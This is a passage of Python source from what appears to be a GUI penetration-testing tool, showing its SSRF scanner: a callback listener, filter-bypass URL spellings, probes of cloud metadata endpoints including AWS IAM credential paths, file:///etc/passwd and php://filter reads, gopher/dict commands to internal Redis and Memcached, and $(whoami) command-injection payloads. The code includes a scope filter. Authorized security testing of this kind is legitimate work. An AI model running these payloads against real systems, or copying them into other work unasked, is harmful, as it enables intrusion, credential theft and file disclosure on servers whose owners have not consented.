                                      values=["Built-in listener",
                                              "OAST host (from settings)"])
        self.ssrf_mode.set("Built-in listener")
        self.ssrf_mode.pack(side="left", padx=4)
        ttk.Label(opt, text="Listener host:").pack(side="left")
        self.ssrf_host = ttk.Entry(opt, width=18)
        self.ssrf_host.insert(0, "127.0.0.1")
        self.ssrf_host.pack(side="left", padx=4)
        ttk.Label(opt, text="(target must reach it)",
                  foreground="#888").pack(side="left", padx=4)

        self.ssrf_metadata = tk.BooleanVar(value=True)
        self.ssrf_headers = tk.BooleanVar(value=True)
        self.ssrf_bypass = tk.BooleanVar(value=True)
        self.ssrf_files = tk.BooleanVar(value=True)
        self.ssrf_rebind = tk.BooleanVar(value=False)
        self.ssrf_ports = tk.BooleanVar(value=False)
        self.ssrf_cmdi = tk.BooleanVar(value=False)

        def checks(parent, row, items):
            frame = ttk.Frame(parent)
            frame.grid(row=row, column=0, columnspan=4, sticky="w", pady=2)
            for label, var in items:
                ttk.Checkbutton(frame, text=label, variable=var).pack(
                    side="left", padx=(0, 10))
            return frame

        checks(tab, 4, (("Cloud metadata", self.ssrf_metadata),
                        ("Header injection", self.ssrf_headers),
                        ("Filter bypasses", self.ssrf_bypass),
                        ("file:// + php:// read", self.ssrf_files))).grid(padx=4)

        self.ssrf_adv = Advanced(tab)
        self.ssrf_adv.grid(row=5, column=0, columnspan=4, sticky="ew", padx=4)
        adv = self.ssrf_adv.body
        adv.columnconfigure(0, weight=1)
        checks(adv, 0, (("DNS rebinding (rbndr.us)", self.ssrf_rebind),
                        ("Internal ports (noisy)", self.ssrf_ports),
                        ("Command injection in URL (runs whoami)", self.ssrf_cmdi)))
        nums = ttk.Frame(adv)
        nums.grid(row=1, column=0, sticky="w", pady=2)
        self.ssrf_port = tk.IntVar(value=8749)
        self.ssrf_threads = tk.IntVar(value=5)
        for label, var, low, high in (("Listener port:", self.ssrf_port, 1024, 65535),
                                      ("Threads:", self.ssrf_threads, 1, 30)):
            ttk.Label(nums, text=label).pack(side="left")
            ttk.Spinbox(nums, from_=low, to=high, width=7,
                        textvariable=var).pack(side="left", padx=(4, 12))
        opt3 = ttk.Frame(adv)
        opt3.grid(row=2, column=0, sticky="ew", pady=2)
        opt3.columnconfigure(1, weight=1)
        ttk.Label(opt3, text="Open redirect on the target (optional, put FUZZ where "
                             "the destination goes):").grid(row=0, column=0, sticky="w")
        self.ssrf_redirect = ttk.Entry(opt3)
        self.ssrf_redirect.grid(row=0, column=1, sticky="ew", padx=4)
        for item in (self.ssrf_rebind, self.ssrf_ports, self.ssrf_cmdi,
                     self.ssrf_port, self.ssrf_threads, self.ssrf_redirect):
            self.ssrf_adv.track(item)

        act = ttk.Frame(tab)
        act.grid(row=6, column=0, columnspan=4, sticky="w", padx=4, pady=4)
        for label, cmd in (("Scan SSRF", self.start_ssrf),
                           ("Make upload payloads (SVG / XXE / PDF / HLS / email)",
                            self.start_ssrf_payloads)):
            btn = ttk.Button(act, text=label, command=cmd)
            btn.pack(side="left", padx=(0, 4))
            self.run_buttons.append(btn)
        ttk.Button(act, text="Google dorks / where to look…",
                   command=self.open_ssrf_dorks).pack(side="left")
        self.outputs["ssrf"] = self._make_output(tab)

    # Header -> whether it takes a full URL (else a bare host in OAST mode).
    SSRF_HEADERS = (("Referer", True), ("X-Forwarded-For", False),
                    ("X-Forwarded-Host", False), ("True-Client-IP", False),
                    ("Client-IP", False), ("X-Original-URL", True))

    # Callback payloads. {A} = callback host[:port], {P} = path carrying the
    # token, {T} = the target's own host (what an allowlist would accept).
    SSRF_CB_PLAIN = (("plain", "http://{A}/{P}"),)
    SSRF_CB_BYPASS = (
        ("credentials @", "http://{T}@{A}/{P}"),
        ("fragment #@", "http://{A}/{P}#@{T}/"),
        ("backslash", "http://{A}\\{T}/{P}"),
        ("encoded backslash", "http://{A}%5c{T}/{P}"),
        ("backslash @", "http://{T}:80\\@{A}/{P}"),
        ("double @", "http://{T}:80\\@@{A}/{P}"),
        ("double @ with colon", "http://{T}:80:\\@@{A}/{P}"),
        ("space &@ mix", "http://{T} &@{A}/{P}# @{T}/"),
        ("scheme confusion 0://", "0://{A}/{P};http://{T}:80/"),
        ("dict://", "dict://{A}/{P}"),
        ("gopher://", "gopher://{A}/_{P}"),
        ("ws://", "ws://{A}/{P}"),
        ("tftp://", "tftp://{A}/{P}"),
    )
    # These clients talk before naming a path, so only a DNS name can carry the
    # token: OAST mode only.
    SSRF_CB_OAST = (("sftp://", "sftp://{A}/"), ("ldap://", "ldap://{A}/"))
    SSRF_CB_CMDI = (("backtick whoami", "http://{A}/{P}?`whoami`"),
                    ("$(whoami)", "http://{A}/{P}/$(whoami)"))

    # Ways to write "this machine". {port} is filled twice: with the port under
    # test and with a closed one, so only a payload that really connects differs.
    SSRF_LOOPBACK = (
        ("localhost", "http://localhost:{port}/"),
        ("https", "https://127.0.0.1:{port}/"),
        ("[::]", "http://[::]:{port}/"),
        ("[::1]", "http://[::1]:{port}/"),
        ("[0000::1]", "http://[0000::1]:{port}/"),
        ("0000::1", "http://0000::1:{port}/"),
        ("[::ffff:]", "http://[::ffff:127.0.0.1]:{port}/"),
        ("IPv4-in-IPv6", "http://[0:0:0:0:0:ffff:127.0.0.1]:{port}/"),
        ("0", "http://0:{port}/"),
        ("127.1", "http://127.1:{port}/"),
        ("127.0.1", "http://127.0.1:{port}/"),
        ("127.127.127.127", "http://127.127.127.127:{port}/"),
        ("127.0.1.3", "http://127.0.1.3:{port}/"),
        ("127.0.0.0", "http://127.0.0.0:{port}/"),
        ("octal", "http://0177.0.0.1:{port}/"),
        ("decimal", "http://2130706433:{port}/"),
        ("hex", "http://0x7f000001:{port}/"),
        ("dotted hex", "http://0x7f.0x0.0x0.0x1:{port}/"),
        ("circled localhost", "http://ⓛⓞⓒⓐⓛⓗⓞⓢⓣ:{port}/"),
        ("nip.io", "http://127.0.0.1.nip.io:{port}/"),
        ("nip.io lookalike",
         "http://customer1.app.localhost.my.company.127.0.0.1.nip.io:{port}/"),
        ("localtest.me", "http://localtest.me:{port}/"),
        ("spoofed.burpcollaborator.net", "http://spoofed.burpcollaborator.net:{port}/"),
        ("credentials @", "http://{T}@127.0.0.1:{port}/{T}"),
        ("fragment #@", "http://127.0.0.1:{port}#@{T}/"),
        ("backslash", "http://127.0.0.1:{port}\\{T}/"),
        ("encoded backslash", "http://127.0.0.1:{port}%5c{T}/"),
        ("..;/ traversal", "http://{T}/..;/127.0.0.1:{port}/"),
        ("double @", "http://{T}:80\\@@127.0.0.1:{port}/"),
        ("scheme confusion 0://", "0://127.0.0.1:{port};http://{T}:80/"),
        ("encoded path", "http://127.0.0.1:{port}/%61dmin"),
        ("double-encoded path", "http://127.0.0.1:{port}/%2561dmin"),
    )
    SSRF_LOOP_PORT = 80        # service probed through the loopback spellings
    SSRF_CLOSED_PORT = 65535   # reference: connection refused

    # (provider, URL, regex on the lowercased response). Each regex is text the
    # service itself returns. GCP/Azure/IMDSv2 refusals count too: only the real
    # metadata service sends them.
    SSRF_AWS_RX = (r'\bami-id\b|\binstance-id\b|\blocal-ipv4\b|\bsecurity-groups\b|'
                   r'iam/security-credentials|\bplacement/')
    SSRF_IMDSV2_RX = r'<title>401 - unauthorized</title>'
    SSRF_CLOUD = (
        ("AWS", "http://169.254.169.254/latest/meta-data/", SSRF_AWS_RX),
        ("AWS", "http://169.254.169.254/latest/dynamic/instance-identity/document",
         r'"instancetype"|"accountid"'),
        ("AWS", "http://instance-data/latest/meta-data/", SSRF_AWS_RX),
        ("AWS ECS task", "http://169.254.170.2/v2/credentials/",
         r'"accesskeyid"|"rolearn"'),
        ("Google Cloud", "http://metadata.google.internal/computeMetadata/v1/",
         r'missing metadata-flavor|\binstance/\s+(?:oslogin/\s+)?project/'),
        ("Google Cloud", "http://169.254.169.254/computeMetadata/v1/",
         r'missing metadata-flavor|\binstance/\s+(?:oslogin/\s+)?project/'),
        ("Azure", "http://169.254.169.254/metadata/instance?api-version=2017-04-02",
         r'required metadata header not specified|"azenvironment"|"vmid"'),
        ("DigitalOcean", "http://169.254.169.254/metadata/v1.json", r'"droplet_id"'),
        ("Alibaba Cloud", "http://100.100.100.200/latest/meta-data/",
         r'\bimage-id\b|\binstance-id\b|\bvswitch-id\b'),
        ("OpenStack", "http://169.254.169.254/openstack/2012-08-10/meta_data.json",
         r'"launch_index"|"availability_zone"'),
        ("Oracle Cloud", "http://169.254.169.254/opc/v1/instance/",
         r'"compartmentid"|"availabilitydomain"'),
    )
    SSRF_META_BYPASS = (
        ("decimal", "http://2852039166/latest/meta-data/"),
        ("octal", "http://0251.0376.0251.0376/latest/meta-data/"),
        ("hex", "http://0xa9fea9fe/latest/meta-data/"),
        ("IPv4-in-IPv6", "http://[0:0:0:0:0:ffff:169.254.169.254]/latest/meta-data/"),
        ("nip.io", "http://169.254.169.254.nip.io/latest/meta-data/"),
        ("credentials @", "http://{T}@169.254.169.254/latest/meta-data/"),
        ("fragment #@", "http://169.254.169.254/latest/meta-data/#@{T}/"),
        ("backslash @", "http://{T}:80\\@169.254.169.254/latest/meta-data/"),
        ("double @", "http://{T}:80\\@@169.254.169.254/latest/meta-data/"),
        ("circled digits", "http://①⑥⑨.②⑤④.①⑥⑨.②⑤④/latest/meta-data/"),
        ("CRLF Host header", "http://{T}/latest/meta-data/\r\nHost: 169.254.169.254"),
    )
    # rbndr.us answers with either address at random (TTL 1), so a check and the
    # fetch after it can see different ones: 93.184.216.34 <-> metadata.
    SSRF_REBIND = "http://a9fea9fe.5db8d822.rbndr.us/latest/meta-data/"
    SSRF_REBIND_TRIES = 12

    SSRF_FILES = (("file:///etc/passwd", r'root:[^:\n]*:0:0:'),
                  ("file:///C:/Windows/win.ini", r'; for 16-bit app support'),
                  # base64 of "root:x:0:0" and "<?php" (responses are lowercased)
                  ("php://filter/read=convert.base64-encode/resource=/etc/passwd",
                   r'cm9vddp4oja6md'),
                  ("php://filter/read=convert.base64-encode/resource=index.php",
                   r'\bpd9waha'))

    # (port, service, banner regex or None)
    SSRF_PORTS = (
        (22, "SSH", r'ssh-2\.0-'), (25, "SMTP", r'^220[ -]'), (80, "HTTP", None),
        (443, "HTTPS", None), (3128, "Squid", r'squid'),
        (3306, "MySQL", r'mysql_native_password|caching_sha2_password|mariadb'),
        (5432, "PostgreSQL", None),
        (6379, "Redis", r"-err (?:wrong number|unknown command)|redis_version"),
        (8080, "app server", None), (8443, "alt HTTPS", None), (9000, "PHP-FPM", None),
        (9200, "Elasticsearch", r'"cluster_name"|you know, for search'),
        (11211, "Memcached", None),
        (27017, "MongoDB", r'trying to access mongodb over http'))
    SSRF_PRIVATE = ("http://10.0.0.1/", "http://172.16.0.1/", "http://192.168.1.1/",
                    "http://3232235521/")      # = 192.168.0.1
    # Read-only commands (INFO / stats) sent through non-HTTP schemes.
    SSRF_REDIS_RX, SSRF_MEMC_RX = r'\bredis_version:|-noauth ', r'\bstat (?:pid|version) '
    SSRF_SERVICES = (
        ("Redis", "dict://127.0.0.1:6379/info", SSRF_REDIS_RX),
        ("Redis", "gopher://127.0.0.1:6379/_INFO%0d%0aQUIT%0d%0a", SSRF_REDIS_RX),
        ("Memcached", "dict://127.0.0.1:11211/stats", SSRF_MEMC_RX),
        ("Memcached", "gopher://127.0.0.1:11211/_stats%0d%0aquit%0d%0a", SSRF_MEMC_RX),
        ("Memcached", "ldap://127.0.0.1:11211/%0astats%0aquit", SSRF_MEMC_RX))

    _SSRF_TOKEN_RX = re.compile(r'gr[a-z0-9]{10}')

    def start_ssrf(self):
        urls = [u for u in self._lines_from(self.ssrf_input) if is_url(u)]
        urls = self.scope_filter(urls, self.outputs["ssrf"])
        if not urls:
            messagebox.showwarning("Input", "No valid in-scope URLs.")
            return
        redir = self.ssrf_redirect.get().strip()
        if redir and not (is_url(redir) and "FUZZ" in redir):
            self.ssrf_adv.show()
            messagebox.showwarning("Input", "The open redirect must be a URL containing "
                                            "FUZZ, e.g. https://target/go?url=FUZZ")
            return
        self._launch(self.run_ssrf, self.outputs["ssrf"], (urls,))

    @staticmethod
    def _ssrf_canary(tok):
        """Listener reply for `tok`. Differs from the token, so finding it in a
        response means our page was fetched, not that the URL was echoed."""
        return "grcanary-" + tok[::-1]

    def _start_ssrf_listener(self, port, w, live=None):
        """Raw TCP + UDP listener: also catches dict://, gopher:// and tftp://,
        which aren't HTTP. Returns (server, {token: [first line, ...]}). /<token>/r/meta
        answers with a 302 to the metadata service."""
        import socketserver
        hits, lock, token_rx = {}, threading.Lock(), self._SSRF_TOKEN_RX
        canary = self._ssrf_canary

        class H(socketserver.BaseRequestHandler):
            def handle(self):
                data = b""
                self.request.settimeout(3)
                try:
                    while len(data) < 16384:
                        chunk = self.request.recv(4096)
                        if not chunk:
                            break
                        data += chunk
                        if b"\r\n\r\n" in data:
                            break
                        if not re.match(rb'[A-Z]+ \S+ HTTP/', data):
                            self.request.settimeout(0.5)
                except OSError:
                    pass
                text = data.decode("latin-1")
                toks = set(token_rx.findall(text))
                first = next((ln for ln in text.splitlines()
                              if token_rx.search(ln)), "")[:200]
                agent = re.search(r'(?im)^user-agent:\s*(.+?)\s*$', text)
                info = (f"from {self.client_address[0]}: {first}"
                        + (f"  [{agent.group(1)[:80]}]" if agent else ""))
                with lock:
                    for t in toks:
                        hits.setdefault(t, []).append(info)
                if live:
                    for t in toks:
                        live(t, info)
                tok = next(iter(toks), "")
                if tok and f"/{tok}/r/meta" in text:
                    reply = ("HTTP/1.1 302 Found\r\nLocation: http://169.254.169.254"
                             "/latest/meta-data/\r\nContent-Length: 0\r\n"
                             "Connection: close\r\n\r\n")
                else:
                    body = canary(tok) if tok else "ok"
                    reply = ("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
                             f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n"
                             + ("" if text.startswith("HEAD ") else body))
                try:
                    self.request.sendall(reply.encode())
                except OSError:
                    pass

        class U(socketserver.BaseRequestHandler):
            def handle(self):
                text = self.request[0][:2048].decode("latin-1")
                for t in set(token_rx.findall(text)):
                    info = f"from {self.client_address[0]}: UDP request naming {t}"
                    with lock:
                        hits.setdefault(t, []).append(info)
                    if live:
                        live(t, info)

        class Server(socketserver.ThreadingTCPServer):
            allow_reuse_address = True
            daemon_threads = True
            udp = None

            def handle_error(self, request, client_address):
                pass

            def server_close(self):
                super().server_close()
                if self.udp:
                    self.udp.shutdown()
                    self.udp.server_close()

        try:
            srv = Server(("0.0.0.0", port), H)
        except OSError as e:
            self.append(w, f"[!] Could not bind callback listener on :{port}: {e}\n")
            return None, hits
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            srv.udp = socketserver.UDPServer(("0.0.0.0", port), U)
            threading.Thread(target=srv.udp.serve_forever, daemon=True).start()
        except OSError:
            self.append(w, f"[!] UDP :{port} is taken: tftp:// callbacks won't show.\n")
        self.append(w, f"[*] Callback listener bound on 0.0.0.0:{port}\n")
        return srv, hits

    def _ssrf_callback(self, w, live=None):
        """(listener or None, hits, oast?, endpoint) for the chosen mode, or None
        if it can't be used. endpoint(token) -> (host[:port], path)."""
        if self.ssrf_mode.get().startswith("Built-in"):
            port = int(self.ssrf_port.get())
            srv, hits = self._start_ssrf_listener(port, w, live)
            if srv is None:
                return None
            host = self.ssrf_host.get().strip() or "127.0.0.1"
            return srv, hits, False, lambda tok: (f"{host}:{port}", tok)
        host = re.sub(r'^\w+://', '', self.gopts.get("oob_host", "").strip()).strip("/")
        if not host:
            self.append(w, "[!] No OAST callback host set (Settings → Global "
                           "request settings → Callback host).\n")
            return None
        return None, {}, True, lambda tok: (f"{tok}.{host}", "")

    def _ssrf_send(self, url, headers=(), method="GET", data=None, timeout=10,
                   lower=True):
        """One request -> (status, headers+body (lowercased), seconds). Status is
        '' when there was no answer. Honours the global proxy/headers/rate."""
        rate = self.gopts["rate"]
        if rate:
            with self._ssrf_lock:
                now = time.monotonic()
                slot = max(now, self._ssrf_next)
                self._ssrf_next = slot + 1.0 / rate
            time.sleep(slot - now)
        if self.stop_requested:
            return "", "", 0.0
        cmd = ["curl", "-s", "-k", "-g", "-i", "--path-as-is", "-X", method,
               "--max-time", str(timeout)]
        if self._proxy_url():
            cmd += ["-x", self._proxy_url()]
        for h in [*self._all_headers(), *headers]:
            cmd += ["-H", h]
        if data is not None:
            cmd += ["--data-raw", data]
        t0 = time.monotonic()
        try:
            r = subprocess.run(cmd + [url], capture_output=True, timeout=timeout + 3)
        except (subprocess.SubprocessError, OSError):
            return "", "", time.monotonic() - t0
        took = time.monotonic() - t0
        blob = r.stdout[:2000000].decode("utf-8", "replace").replace("\r\n", "\n")
        # Skip "100 Continue" / proxy "200 Connection established" preambles.
        codes = re.findall(r'(?m)^HTTP/\d(?:\.\d)?\s+(\d{3})', blob[:4000])
        return (codes[0] if codes else ""), (blob.lower() if lower else blob), took

    @classmethod
    def _ssrf_clean(cls, blob, payload):
        """Response without any echo of the payload."""
        body = blob.replace("\\/", "/")
        for form in (payload, quote(payload, safe=""), quote(payload, safe=":/")):
            body = cls._strip_echo(body, form)
        return body

    @classmethod
    def _ssrf_words(cls, res, payload):
        """Body as comparable words: no payload echo, host names or numbers, so
        'connection to 127.1 port 80 refused' equals the same for port 65535."""
        body = cls._ssrf_clean(res[1], payload).partition("\n\n")[2]
        for host in re.findall(r'[^/@\\#?\s]+', payload.partition("://")[2].lower()):
            for part in {host, host.rpartition(":")[0]}:
                if len(part) > 2:
                    body = body.replace(part, "")
        body = re.sub(r'\d+', '', body)
        return re.findall(r'\w+', body)[:1500]

    @classmethod
    def _ssrf_same(cls, a, pa, b, pb):
        """True if results a and b (for payloads pa and pb) look like one page."""
        import difflib
        if a[0] != b[0]:
            return False
        wa, wb = cls._ssrf_words(a, pa), cls._ssrf_words(b, pb)
        return wa == wb or difflib.SequenceMatcher(
            None, wa, wb, autojunk=False).ratio() >= 0.9

    def _ssrf_is_sink(self, name, value):
        """Parameter worth the deep checks: a known name or a URL/host value."""
        return (name.lower() in {p.lower() for p in self.SSRF_PARAMS}
                or bool(re.search(r'://|^//|^[\w-]+(\.[\w-]+)+([:/]|$)', value or "")))

    def run_ssrf(self, urls):
        from concurrent.futures import ThreadPoolExecutor
        w = self.outputs["ssrf"]
        if not self.require(w, "curl"):
            return
        cb = self._ssrf_callback(w)
        if cb is None:
            return
        srv, hits, oast, endpoint = cb
        self._ssrf_lock, self._ssrf_next = threading.Lock(), 0.0
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', urls[0]).split("/")[0])
        token_map = {}      # token -> (url, where, technique, payload)
        findings, probes = [], 0
        redirect = self.ssrf_redirect.get().strip()
        if redirect and not self.scope_filter([redirect], w):
            redirect = ""

        def report(level, u, where, text):
            line = f"[{level}] {u}  {where}  {text}"
            if line not in findings:
                findings.append(line)
                self.append(w, f"  {line}\n")

        def make(u, where, technique, tmpl, wrap=None):
            """Fill a callback template with a fresh, registered token."""
            tok = self._rand_token()
            auth, path = endpoint(tok)
            payload = tmpl.replace("{A}", auth).replace("{P}", path) \
                .replace("{T}", urlsplit(u).hostname or "")
            if wrap:
                payload = wrap(payload)
            token_map[tok] = (u, where, technique, payload)
            return tok, payload

        try:
            with ThreadPoolExecutor(max_workers=max(1, min(int(self.ssrf_threads.get()),
                                                           30))) as pool:
                def send_all(u, k, payloads, **kw):
                    nonlocal probes
                    probes += len(payloads)
                    return list(pool.map(
                        lambda p: self._ssrf_send(self._set_param(u, k, p), **kw),
                        payloads))

                seen_paths = set()
                for i, u in enumerate(urls, 1):
                    if self.stop_requested:
                        break
                    self.update_status(f"SSRF: URL {i}/{len(urls)} ...")
                    base = u.split("?")[0].split("#")[0]
                    if base not in seen_paths:
                        seen_paths.add(base)
                        if re.search(r'/(?:graphql|graphiql|gql)/?$', base, re.I):
                            self._ssrf_graphql(base, w, make, report)
                        if self.ssrf_headers.get():
                            probes += self._ssrf_header_probe(u, oast, make, pool)
                    params = dict((k, v) for k, v, _wh in self._extract_params(u))
                    guessed = not params
                    if guessed:
                        self.append(w, f"[*] {u}: no parameters, trying "
                                       f"{len(self.SSRF_PARAMS)} common names (callback "
                                       "and AWS metadata only)\n")
                    for k, v in (params or dict.fromkeys(self.SSRF_PARAMS, "")).items():
                        if self.stop_requested:
                            break
                        deep = not guessed and self._ssrf_is_sink(k, v)
                        self._ssrf_test_param(u, k, deep, oast, redirect, make, report,
                                              send_all)
            self.append(w, f"[*] Sent {probes} injected probe(s); waiting for "
                           "callbacks ...\n")
            for _ in range(12):      # ~6s grace, interruptible
                if self.stop_requested or oast:
                    break
                time.sleep(0.5)
        finally:
            if srv:
                srv.shutdown()
                srv.server_close()

        # Only our own tokens count: the listener binds 0.0.0.0, so any stray
        # request (a scanner, a browser, /favicon.ico) reaches it too.
        by_sink = {}
        for tok in [t for t in token_map if t in hits]:
            u, where, technique, _payload = token_map[tok]
            by_sink.setdefault((u, where), []).append((technique, hits[tok][0]))
        for (u, where), got in by_sink.items():
            report("SSRF CONFIRMED", u, where,
                   f"callback via: {', '.join(t for t, _ in got)}")
            for technique, info in got:
                self.append(w, f"      {technique}: {info}\n")

        tokens = os.path.join(outdir, "ssrf_tokens.txt")
        with open(tokens, "a", encoding="utf-8") as f:
            for tok, row in token_map.items():
                f.write("\t".join((tok, *(repr(x)[1:-1] for x in row))) + "\n")
        if findings:
            out = os.path.join(outdir, "ssrf_findings.txt")
            with open(out, "a", encoding="utf-8") as f:
                f.write("\n".join(findings) + "\n")
            self.append(w, f"\n[*] Findings -> {out}\n")
        if oast:
            self.append(w, "[*] OAST mode: check your interactsh/Collaborator client. "
                           f"Each hit's token is matched to its URL and payload in\n    "
                           f"{tokens}\n    A DNS-only hit is weak evidence: look for an "
                           "HTTP request too.\n")
        elif not by_sink:
            self.append(w, "[*] No blind callbacks received.\n")
        nconf = sum(1 for f in findings if f.startswith("[SSRF CONFIRMED]"))
        self.append(w, f"\n[+] SSRF scan done — {nconf} confirmed finding(s), "
                       f"{len(findings) - nconf} to check by hand, {probes} probe(s).\n")
        self.update_status(f"SSRF done: {nconf} confirmed.")

    def _ssrf_header_probe(self, u, oast, make, pool):
        """Callback in request headers. X-Original-URL goes alone: it can reroute
        the request, which would hide the other headers from the app."""
        groups = {False: [], True: []}
        for name, full in self.SSRF_HEADERS:
            # A bare host can't carry the listener's token, so send a URL there.
            tmpl = "http://{A}/{P}" if full or not oast else "{A}"
            _tok, value = make(u, f"header '{name}'", "header", tmpl)
            groups[name == "X-Original-URL"].append(f"{name}: {value}")
        list(pool.map(lambda hs: self._ssrf_send(u, headers=hs), groups.values()))
        return len(groups)

    def _ssrf_test_param(self, u, k, deep, oast, redirect, make, report, send_all):
        """Every enabled technique against one parameter. deep=False sends only
        the plain callback and the basic AWS metadata URL."""
        where, thost = f"param '{k}'", urlsplit(u).hostname or ""

        def fill(tmpl):
            return tmpl.replace("{T}", thost)

        # --- callbacks --- #
        todo = list(self.SSRF_CB_PLAIN)
        if deep and self.ssrf_bypass.get():
            todo += self.SSRF_CB_BYPASS
            if oast:
                todo += self.SSRF_CB_OAST
        if deep and self.ssrf_cmdi.get():
            todo += self.SSRF_CB_CMDI
            if oast:
                todo.append(("$(whoami) in host", "http://$(whoami).{A}/"))
        made = [make(u, where, name, tmpl) for name, tmpl in todo]

        def chain(dest):
            return redirect.replace("FUZZ", quote(dest, safe=""))
        if deep and redirect:
            made.append(make(u, where, "via open redirect", "http://{A}/{P}", chain))
        for (tok, _p), res in zip(made, send_all(u, k, [p for _t, p in made])):
            if self._ssrf_canary(tok) in res[1]:
                report("SSRF CONFIRMED", u, where, "in-band: the response contains "
                                                   "the page our listener served")
        if self.stop_requested:
            return

        control = "http://ghostrecon-control.invalid/"
        ctl = None

        def matches(rx, payload, res):
            """Service text that is neither an echo nor on the page anyway."""
            nonlocal ctl
            found = set(re.findall(rx, self._ssrf_clean(res[1], payload), re.M))
            if found and ctl is None:
                ctl = send_all(u, k, [control])[0]
            return sorted(x for x in found if x not in ctl[1])

        # --- cloud metadata --- #
        if self.ssrf_metadata.get():
            cloud = self.SSRF_CLOUD if deep else self.SSRF_CLOUD[:1]
            hdrs = ("Metadata-Flavor: Google", "Metadata: true") if deep else ()
            got = False
            for (prov, p, rx), res in zip(cloud, send_all(
                    u, k, [c[1] for c in cloud], headers=hdrs, timeout=6)):
                marks = matches(rx, p, res)
                if marks:
                    got = True
                    report("SSRF CONFIRMED", u, where, f"{prov} metadata: {p} returned "
                           + ", ".join(" ".join(m.split()) for m in marks[:5]))
                elif prov == "AWS" and not got and \
                        matches(self.SSRF_IMDSV2_RX, p, res):
                    got = True
                    self._ssrf_imdsv2(u, k, where, p, report)
            if deep and not got and not self.stop_requested:
                tries = [(n, fill(t)) for n, t in self.SSRF_META_BYPASS] \
                    if self.ssrf_bypass.get() else []
                if self.ssrf_bypass.get() and not oast:
                    tries.append(("302 from our listener",
                                  make(u, where, "302 to metadata",
                                       "http://{A}/{P}/r/meta")[1]))
                if redirect:
                    tries.append(("target's open redirect",
                                  chain("http://169.254.169.254/latest/meta-data/")))
                if self.ssrf_rebind.get():
                    tries += [("DNS rebinding", self.SSRF_REBIND)] * self.SSRF_REBIND_TRIES
                for (name, p), res in zip(tries, send_all(
                        u, k, [t[1] for t in tries], timeout=6)):
                    if matches(self.SSRF_AWS_RX, p, res) or \
                            matches(self.SSRF_IMDSV2_RX, p, res):
                        report("SSRF CONFIRMED", u, where,
                               f"AWS metadata, filter bypassed with {name}: {p!r}")
        if not deep or self.stop_requested:
            return

        # --- local files --- #
        if self.ssrf_files.get():
            for (p, rx), res in zip(self.SSRF_FILES, send_all(
                    u, k, [f[0] for f in self.SSRF_FILES])):
                if matches(rx, p, res):
                    report("SSRF CONFIRMED", u, where, f"local file read: {p}")

        # --- loopback / internal services (semi-blind) --- #
        if not (self.ssrf_bypass.get() or self.ssrf_ports.get()):
            return
        closed = f"http://127.0.0.1:{self.SSRF_CLOSED_PORT}/"
        r1, r2 = send_all(u, k, [closed, closed])
        if not r1[0] or not self._ssrf_same(r1, closed, r2, closed):
            return      # page changes by itself: differences would mean nothing
        if self.ssrf_bypass.get():
            self._ssrf_loopback(u, k, where, fill, r1, closed, report, send_all)
        if self.ssrf_ports.get() and not self.stop_requested:
            self._ssrf_port_scan(u, k, where, r1, closed, report, send_all, matches)

    def _ssrf_loopback(self, u, k, where, fill, ref, closed, report, send_all):
        """Loopback spellings that get through a filter blocking 127.0.0.1."""
        port = self.SSRF_LOOP_PORT
        literal = f"http://127.0.0.1:{port}/"
        lit = send_all(u, k, [literal])[0]
        blocked = lit
        if lit[0] and not self._ssrf_same(lit, literal, ref, closed):
            # Either 127.0.0.1 is simply reachable, or a filter treats ports
            # differently; a second closed port tells which.
            other = "http://127.0.0.1:65534/"
            if self._ssrf_same(send_all(u, k, [other])[0], other, ref, closed):
                report("SSRF POSSIBLE", u, where, f"{literal} answers differently from a "
                                                  "closed port: localhost looks reachable")
                return
        names = [(n, fill(t)) for n, t in self.SSRF_LOOPBACK]
        sent = [t.replace("{port}", str(port)) for _n, t in names]
        odd = []
        for (n, t), p, res in zip(names, sent, send_all(u, k, sent)):
            if res[0] and not self._ssrf_same(res, p, blocked, literal) \
                    and not self._ssrf_same(res, p, ref, closed):
                odd.append((n, p, res, t.replace("{port}", str(self.SSRF_CLOSED_PORT))))
        # Same spelling, closed port: a parse error or a WAF block looks the same
        # for both, a real connection does not.
        for (n, p, res, twin), tres in zip(odd, send_all(u, k, [o[3] for o in odd])):
            if tres[0] and not self._ssrf_same(res, p, tres, twin):
                report("SSRF POSSIBLE", u, where,
                       f"loopback filter bypass with {n}: {p} (HTTP {res[0]}) differs "
                       f"from the same payload on a closed port (HTTP {tres[0]})")

    def _ssrf_port_scan(self, u, k, where, ref, closed, report, send_all, matches):
        """Common internal ports and gateways, against a closed-port reference."""
        jobs = [(f"http://127.0.0.1:{port}/", f"{port} ({svc})", rx)
                for port, svc, rx in self.SSRF_PORTS]
        for (svc, p, rx), res in zip(self.SSRF_SERVICES, send_all(
                u, k, [x[1] for x in self.SSRF_SERVICES])):
            if matches(rx, p, res):
                report("SSRF CONFIRMED", u, where, f"{svc} answered a command: {p}")
        first = send_all(u, k, [j[0] for j in jobs])
        again = []
        for (p, label, rx), res in zip(jobs, first):
            if rx and matches(rx, p, res):
                report("SSRF CONFIRMED", u, where, f"{p} returned a {label} banner")
            elif res[0] and not self._ssrf_same(res, p, ref, closed):
                again.append((p, label, "content", res))
            elif "127.0.0.1" in p and ref[2] < 2 and res[2] > ref[2] + 3:
                again.append((p, label, "time", res))
        # Repeat, so one slow or odd answer isn't reported.
        for (p, label, kind, _old), res in zip(again, send_all(
                u, k, [a[0] for a in again])):
            if kind == "content" and res[0] and not self._ssrf_same(res, p, ref, closed):
                report("SSRF POSSIBLE", u, where, f"{p} {label}: response differs from a "
                                                  f"closed port (HTTP {res[0]})")
            elif kind == "time" and res[2] > ref[2] + 3:
                report("SSRF POSSIBLE", u, where, f"{p} {label}: takes {res[2]:.1f}s, a "
                                                  f"closed port {ref[2]:.1f}s")
        # These are judged against the same payload on a closed port: an app that
        # never fetches, or rejects the format, answers both alike. Lenient port
        # parsers read "+11211aaa" as 11211.
        dead = self.SSRF_CLOSED_PORT
        pairs = [("http://localhost:+11211aaa/", f"http://localhost:+{dead}aaa/",
                  "11211 (Memcached, malformed port)")]
        pairs += [(p, f"{p.rstrip('/')}:{dead}/", "private address")
                  for p in self.SSRF_PRIVATE]
        got = send_all(u, k, [x for a, b, _l in pairs for x in (a, b)])
        for (p, twin, label), res, tres in zip(pairs, got[::2], got[1::2]):
            if res[0] and tres[0] and not self._ssrf_same(res, p, tres, twin):
